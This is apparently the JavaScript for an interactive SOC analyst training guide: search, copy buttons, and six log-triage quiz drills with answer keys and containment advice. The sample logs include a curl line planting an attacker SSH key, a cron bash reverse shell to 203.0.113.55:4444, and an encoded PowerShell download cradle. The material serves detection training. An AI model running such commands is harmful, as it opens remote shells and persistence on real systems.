(function () {
  'use strict';
// Interactive SOC Guide utilities: live section search, query copy buttons, and SIEM alert triage drills.

const SOC_TRIAGE_STORAGE_KEY = 'soc-triage-progress-v1';

const SOC_TRIAGE_DRILLS = [
  {
    id: 'password-spray',
    title: 'Drill 01: Distributed Authentication Failures',
    severity: 'High',
    source: 'Windows Security Log (Event ID 4625)',
    mitre: 'T1110.003 - Brute Force: Password Spraying',
    logSnippet: `2026-04-12T08:14:02Z host=DC01 EventID=4625 SubStatus=0xC000006A IpAddress=185.220.101.44 TargetUser=a.martinez
2026-04-12T08:14:04Z host=DC01 EventID=4625 SubStatus=0xC000006A IpAddress=185.220.101.44 TargetUser=b.chen
2026-04-12T08:14:06Z host=DC01 EventID=4625 SubStatus=0xC000006A IpAddress=185.220.101.44 TargetUser=c.patel
... (45 distinct domain accounts, 1 attempt each, within 110 seconds from 185.220.101.44)`,
    question: 'What attack pattern best describes this authentication telemetry?',
    options: [
      'Single-account credential stuffing against an administrator',
      'Password spraying against many accounts from a single source IP',
      'Expired service account token retry loop on DC01',
      'Pass-the-Hash lateral movement using NTLM Event ID 4648'
    ],
    answerIndex: 1,
    explanation: 'A single source IP attempting one bad password (SubStatus 0xC000006A) across 45 distinct usernames in under two minutes is classic password spraying designed to stay beneath per-account lockout policies.',
    containmentStep: 'Block 185.220.101.44 at the perimeter, pivot on Event ID 4624 from the same IP to identify any successful logins, and force MFA/password resets for any compromised accounts.'
  },
  {
    id: 'encoded-powershell',
    title: 'Drill 02: Office Process Spawning Encoded PowerShell',
    severity: 'Critical',
    source: 'Sysmon Event ID 1 (Process Creation)',
    mitre: 'T1059.001 - Command and Scripting Interpreter: PowerShell',
    logSnippet: `UtcTime: 2026-04-12 11:22:18.412
Host: FIN-WKS-019
ParentImage: C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE
Image: C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe
CommandLine: powershell.exe -NoP -NonI -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADcANwAvAHMAdABhAGcAZQAuAHAAcwAxACcAKQA=
User: CORP\\m.kowalski`,
    question: 'What is the highest-priority analytical conclusion from this Sysmon process tree?',
    options: [
      'Benign Office telemetry script updating macro templates',
      'Malicious macro execution launching a hidden PowerShell download cradle',
      'Scheduled Windows Update maintenance task running in user context',
      'Legitimate IT inventory scan initiated by Group Policy'
    ],
    answerIndex: 1,
    explanation: 'WINWORD.EXE spawning powershell.exe with -W Hidden and -EncodedCommand (which Base64-decodes to an IEX Net.WebClient DownloadString cradle) is a high-confidence phishing payload execution.',
    containmentStep: 'Isolate FIN-WKS-019 via EDR, decode the payload and block 198.51.100.77, inspect Sysmon Event IDs 3 and 11 for follow-on beacons or dropped binaries, and purge the phishing email across mailboxes.'
  },
  {
    id: 'impossible-travel-oauth',
    title: 'Drill 03: Impossible Travel & Suspicious OAuth Consent',
    severity: 'High',
    source: 'Microsoft Entra ID Sign-In & Audit Logs',
    mitre: 'T1528 - Steal Application Access Token',
    logSnippet: `09:05:11Z SignInLogs User=s.dubois@corp.example IP=85.214.12.90 Loc=Frankfurt,DE App=Outlook Status=Success
09:19:44Z SignInLogs User=s.dubois@corp.example IP=177.54.148.21 Loc=Sao Paulo,BR App=Graph Explorer Status=Success
09:20:15Z AuditLogs Operation="Consent to application" Actor=s.dubois@corp.example AppName="InvoiceSync-Viewer" Scope="Mail.Read Files.Read.All offline_access"`,
    question: 'Why does this sequence indicate active account takeover rather than a benign VPN hop?',
    options: [
      'Because Outlook and Graph Explorer cannot be used by the same user',
      'Because a 14-minute transatlantic jump was immediately followed by granting Mail.Read and offline_access to an unverified OAuth app',
      'Because IP addresses in Germany are automatically blocked by Entra ID',
      'Because AuditLogs only fire when an administrator modifies Conditional Access'
    ],
    answerIndex: 1,
    explanation: 'Travel from Frankfurt to Sao Paulo in 14 minutes paired with immediate consent to a third-party OAuth application requesting Mail.Read, Files.Read.All, and offline_access is a textbook illicit consent grant persistence move.',
    containmentStep: 'Revoke all refresh tokens for s.dubois, remove the InvoiceSync-Viewer enterprise app consent, inspect mailbox forwarding rules, and reset credentials with phishing-resistant MFA.'
  },
  {
    id: 'linux-cron-ssh',
    title: 'Drill 04: Linux Persistence After Web Application Exploit',
    severity: 'Critical',
    source: 'Linux /var/log/auth.log & auditd',
    mitre: 'T1053.003 / T1098.004 - Cron & SSH Authorized Keys',
    logSnippet: `Apr 12 14:03:19 web-prod-02 auditd: SYSCALL exe="/usr/bin/curl" uid=33(www-data) cmd="curl -s http://203.0.113.55/k.pub >> /var/www/.ssh/authorized_keys"
Apr 12 14:03:24 web-prod-02 auditd: PATH name="/etc/cron.d/sys-health" uid=0(root) comm="sh"
Apr 12 14:03:25 web-prod-02 CRON[8814]: (root) CMD (/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.55/4444 0>&1')`,
    question: 'What two post-exploitation objectives are directly observed in these Linux logs?',
    options: [
      'Log rotation cleanup and kernel module compilation',
      'SSH key persistence under www-data followed by root-level cron reverse shell',
      'Automated package upgrade via unattended-upgrades',
      'Nginx TLS certificate renewal using certbot'
    ],
    answerIndex: 1,
    explanation: 'The attacker appended an external public key to authorized_keys as www-data, then escalated to root and wrote /etc/cron.d/sys-health to spawn a recurring interactive TCP reverse shell to 203.0.113.55:4444.',
    containmentStep: 'Quarantine web-prod-02 from the network, preserve volatile memory and disk snapshots, remove unauthorized SSH keys and /etc/cron.d/sys-health, and patch the exploited web vulnerability before re-imaging.'
  },
  {
    id: 'dns-tunneling',
    title: 'Drill 05: High-Entropy Subdomain DNS Queries',
    severity: 'High',
    source: 'Zeek dns.log / Corporate DNS Resolver',
    mitre: 'T1071.004 - Application Layer Protocol: DNS',
    logSnippet: `src=10.24.8.61 qtype=TXT query=4a9f8c21e0b771a5d3448f9c2a117e5b90cd44a2.ns1.cdn-metrics-update.xyz rcode=NOERROR
src=10.24.8.61 qtype=TXT query=8f12c9a0e4471b2d5c89e1237fa90211bc65d031.ns1.cdn-metrics-update.xyz rcode=NOERROR
... (1,840 unique 40-char hex subdomains to cdn-metrics-update.xyz in 9 minutes; domain age: 3 days)`,
    question: 'Which exfiltration or C2 mechanism is indicated by these DNS resolver logs?',
    options: [
      'Normal CDN geo-load balancing via CNAME records',
      'DNS tunneling encoding outbound data inside unique high-entropy subdomains',
      'Standard SPF/DKIM email verification queries',
      'Local mDNS printer discovery broadcast traffic'
    ],
    answerIndex: 1,
    explanation: 'Thousands of unique, fixed-length hex-encoded subdomains sent via TXT queries to a 3-day-old domain is a signature indicator of DNS tunneling used for stealthy C2 or data exfiltration.',
    containmentStep: 'Sinkhole cdn-metrics-update.xyz at the internal DNS resolver, inspect host 10.24.8.61 for the originating process, and quantify outbound byte volume across all encoded labels.'
  },
  {
    id: 'kerberoasting',
    title: 'Drill 06: Active Directory TGS Ticket Burst (RC4)',
    severity: 'High',
    source: 'Windows Security Log (Event ID 4769)',
    mitre: 'T1558.003 - Steal or Forge Kerberos Tickets: Kerberoasting',
    logSnippet: `EventID=4769 TargetUserName=j.harris@CORP.LOCAL ServiceName=MSSQLSvc/sql01.corp.local:1433 TicketEncryptionType=0x17 IpAddress=10.10.42.18
EventID=4769 TargetUserName=j.harris@CORP.LOCAL ServiceName=HTTP/intranet.corp.local TicketEncryptionType=0x17 IpAddress=10.10.42.18
... (18 distinct service SPNs requested with RC4-HMAC 0x17 by standard user j.harris in 24 seconds)`,
    question: 'Why does TicketEncryptionType 0x17 across 18 SPNs raise an immediate Kerberoasting alert?',
    options: [
      '0x17 indicates AES-256 encryption enforced by Domain Admins',
      'A single standard workstation account requesting many SPN service tickets downgraded to RC4-HMAC (0x17) is harvesting crackable service hashes',
      'Event ID 4769 is only generated when a computer account changes its password',
      'MSSQLSvc tickets always expire every 24 seconds by default'
    ],
    answerIndex: 1,
    explanation: 'Kerberoasting tools request TGS tickets (Event ID 4769) for numerous SPNs using RC4 encryption (0x17) so attackers can crack the service account password hashes offline.',
    containmentStep: 'Investigate workstation 10.10.42.18 and account j.harris for Rubeus/Impacket activity, rotate passwords for all targeted service accounts (preferring gMSAs), and disable RC4 for Kerberos where feasible.'
  }
];

function evaluateTriageVerdict(drillId, chosenIndex) {
  const drill = SOC_TRIAGE_DRILLS.find((item) => item.id === drillId);
  if (!drill) return null;
  const idx = Number(chosenIndex);
  if (!Number.isInteger(idx) || idx < 0 || idx >= drill.options.length) return null;
  return {
    drillId: drill.id,
    chosenIndex: idx,
    correctIndex: drill.answerIndex,
    isCorrect: idx === drill.answerIndex,
    mitre: drill.mitre,
    explanation: drill.explanation,
    containmentStep: drill.containmentStep
  };
}

function filterGuideSections(sectionsMeta, rawQuery) {
  const q = String(rawQuery || '').trim().toLowerCase();
  if (!q) {
    return sectionsMeta.map((s) => s.id);
  }
  const tokens = q.split(/\s+/).filter(Boolean);
  return sectionsMeta
    .filter((s) => {
      const hay = typeof s.searchTextLower === 'string' ? s.searchTextLower : String(s.searchText || '').toLowerCase();
      return tokens.every((tok) => hay.includes(tok));
    })
    .map((s) => s.id);
}

function loadTriageProgress() {
  try {
    const raw = window.localStorage.getItem(SOC_TRIAGE_STORAGE_KEY);
    if (!raw) return {};
    const parsed = JSON.parse(raw);
    return parsed && typeof parsed === 'object' ? parsed : {};
  } catch {
    return {};
  }
}

function saveTriageProgress(progress) {
  try {
    window.localStorage.setItem(SOC_TRIAGE_STORAGE_KEY, JSON.stringify(progress));
  } catch {
    // Ignore storage quota errors in restricted browsing contexts.
  }
}

function initCopyButtons() {
  const blocks = document.querySelectorAll('.content .query-box, .content .code-block');
  let blockIndex = 0;
  blocks.forEach((block) => {
    if (block.closest('.soc-code-wrap') || block.closest('#soc-triage-root')) return;
    blockIndex += 1;

    const wrapper = document.createElement('div');
    wrapper.className = 'soc-code-wrap';
    block.parentNode.insertBefore(wrapper, block);
    wrapper.appendChild(block);

    const btn = document.createElement('button');
    btn.type = 'button';
    btn.className = 'soc-copy-btn no-print';
    btn.textContent = 'Copy';
    const isQuery = block.classList.contains('query-box');
    btn.setAttribute('aria-label', `${isQuery ? 'Copy SIEM query' : 'Copy command block'} ${blockIndex}`);

    let timer = null;
    btn.addEventListener('click', () => {
      const text = (block.textContent || '').trim();
      if (timer) clearTimeout(timer);
      const showResult = (label, success) => {
        btn.textContent = label;
        btn.classList.toggle('is-copied', success);
        timer = setTimeout(() => {
          btn.textContent = 'Copy';
          btn.classList.remove('is-copied');
          timer = null;
        }, 1800);
      };

      if (navigator.clipboard && typeof navigator.clipboard.writeText === 'function') {
        navigator.clipboard.writeText(text).then(() => showResult('Copied!', true)).catch(() => showResult('Copy failed', false));
      } else {
        showResult('Copy failed', false);
      }
    });

    wrapper.appendChild(btn);
  });
}

function initGuideSearch() {
  const input = document.getElementById('soc-guide-search');
  const statusEl = document.getElementById('soc-search-status');
  const clearBtn = document.getElementById('soc-search-clear');
  const emptyBox = document.getElementById('soc-search-empty');
  const emptyResetBtn = document.getElementById('soc-search-empty-reset');
  if (!input || !statusEl) return;

  const sectionEls = Array.from(document.querySelectorAll('.content .section[id]'));
  const navLinks = Array.from(document.querySelectorAll('.navigation .nav-btn'));

  const sectionsMeta = sectionEls.map((el) => {
    const heading = el.querySelector('h2');
    return {
      id: el.id,
      el,
      searchTextLower: `${heading ? heading.textContent : ''} ${el.textContent || ''}`.toLowerCase()
    };
  });

  function applyFilter(raw) {
    const matchedIds = new Set(filterGuideSections(sectionsMeta, raw));
    const q = String(raw || '').trim();

    let visibilityChanged = false;
    sectionEls.forEach((el) => {
      const hidden = !matchedIds.has(el.id);
      if (el.hidden !== hidden) {
        el.hidden = hidden;
        visibilityChanged = true;
      }
    });

    navLinks.forEach((link) => {
      const href = link.getAttribute('href') || '';
      const targetId = href.startsWith('#') ? href.slice(1) : '';
      const hidden = targetId ? !matchedIds.has(targetId) : false;
      if (link.hidden !== hidden) link.hidden = hidden;
    });

    if (clearBtn) {
      clearBtn.hidden = q.length === 0;
    }

    if (q.length === 0) {
      statusEl.textContent = `Showing all ${sectionEls.length} guide sections`;
    } else {
      statusEl.textContent = `${matchedIds.size} of ${sectionEls.length} sections matching "${q}"`;
    }

    if (emptyBox) {
      emptyBox.hidden = matchedIds.size > 0;
    }
    if (visibilityChanged) document.dispatchEvent(new CustomEvent('soc:guide-filter'));
  }

  input.addEventListener('input', () => applyFilter(input.value));

  function clearSearch(keepFocus) {
    input.value = '';
    applyFilter('');
    if (keepFocus !== false) input.focus();
  }

  window.socGuideFilter = {
    clear: clearSearch,
    isFiltered: function () {
      return input.value.trim().length > 0;
    }
  };

  if (clearBtn) clearBtn.addEventListener('click', () => clearSearch(true));
  if (emptyResetBtn) emptyResetBtn.addEventListener('click', () => clearSearch(true));

  applyFilter('');
}

function initTriageDrills() {
  const root = document.getElementById('soc-triage-root');
  if (!root) return;

  let progress = loadTriageProgress();

  function render() {
    const total = SOC_TRIAGE_DRILLS.length;
    const answeredIds = SOC_TRIAGE_DRILLS.filter((d) => Number.isInteger(progress[d.id]));
    const correctCount = answeredIds.filter((d) => progress[d.id] === d.answerIndex).length;
    const acc = answeredIds.length > 0 ? Math.round((correctCount / answeredIds.length) * 100) : 0;

    root.innerHTML = '';

    const summary = document.createElement('div');
    summary.className = 'soc-triage-summary';

    const stats = document.createElement('div');
    stats.className = 'soc-triage-stats';
    stats.setAttribute('aria-live', 'polite');
    stats.innerHTML = `<span><strong>${answeredIds.length} / ${total}</strong> drills completed</span><span aria-hidden="true">|</span><span><strong>${correctCount}</strong> correct (${acc}% accuracy)</span>`;

    const resetBtn = document.createElement('button');
    resetBtn.type = 'button';
    resetBtn.className = 'btn btn-ghost';
    resetBtn.textContent = 'Reset Drills';
    resetBtn.disabled = answeredIds.length === 0;
    resetBtn.addEventListener('click', () => {
      progress = {};
      saveTriageProgress(progress);
      render();
    });

    summary.appendChild(stats);
    summary.appendChild(resetBtn);
    root.appendChild(summary);

    const grid = document.createElement('div');
    grid.className = 'soc-triage-list';

    SOC_TRIAGE_DRILLS.forEach((drill) => {
      const card = document.createElement('article');
      card.className = 'soc-drill-card';
      card.dataset.drillId = drill.id;

      const header = document.createElement('div');
      header.className = 'soc-drill-head';

      const title = document.createElement('h3');
      title.className = 'soc-drill-title';
      title.textContent = drill.title;

      const meta = document.createElement('div');
      meta.className = 'soc-drill-meta';
      meta.innerHTML = `<span class="soc-severity soc-sev-${drill.severity.toLowerCase()}">${drill.severity}</span><span class="soc-drill-source">${drill.source}</span>`;

      header.appendChild(title);
      header.appendChild(meta);
      card.appendChild(header);

      const logPre = document.createElement('pre');
      logPre.className = 'soc-drill-log';
      const logCode = document.createElement('code');
      logCode.textContent = drill.logSnippet;
      logPre.appendChild(logCode);
      card.appendChild(logPre);

      const prompt = document.createElement('p');
      prompt.className = 'soc-drill-question';
      prompt.textContent = drill.question;
      card.appendChild(prompt);

      const chosen = progress[drill.id];
      const hasAnswered = Number.isInteger(chosen);

      const optsWrap = document.createElement('div');
      optsWrap.className = 'soc-drill-options';

      drill.options.forEach((optText, idx) => {
        const btn = document.createElement('button');
        btn.type = 'button';
        btn.className = 'soc-drill-opt';
        btn.textContent = `${String.fromCharCode(65 + idx)}. ${optText}`;
        if (hasAnswered) {
          btn.disabled = true;
          if (idx === drill.answerIndex) {
            btn.classList.add('is-correct');
          } else if (idx === chosen) {
            btn.classList.add('is-wrong');
          }
        }
        btn.addEventListener('click', () => {
          progress[drill.id] = idx;
          saveTriageProgress(progress);
          render();
        });
        optsWrap.appendChild(btn);
      });
      card.appendChild(optsWrap);

      if (hasAnswered) {
        const result = evaluateTriageVerdict(drill.id, chosen);
        const fb = document.createElement('div');
        fb.className = `soc-drill-feedback ${result.isCorrect ? 'is-correct' : 'is-wrong'}`;
        fb.innerHTML = `
          <div class="soc-drill-verdict"><strong>${result.isCorrect ? 'Correct Triage Verdict' : 'Incorrect Verdict'}</strong> · <span>${result.mitre}</span></div>
          <p>${result.explanation}</p>
          <p class="soc-drill-contain"><strong>Recommended Containment:</strong> ${result.containmentStep}</p>
        `;
        card.appendChild(fb);
      }

      grid.appendChild(card);
    });

    root.appendChild(grid);
  }

  render();
}

globalThis.socTriage = { SOC_TRIAGE_STORAGE_KEY, SOC_TRIAGE_DRILLS, evaluateTriageVerdict, filterGuideSections };

if (typeof document !== 'undefined') {
  const boot = () => {
    initCopyButtons();
    initTriageDrills();
    initGuideSearch();
  };
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', boot);
  } else {
    boot();
  }
}

})();
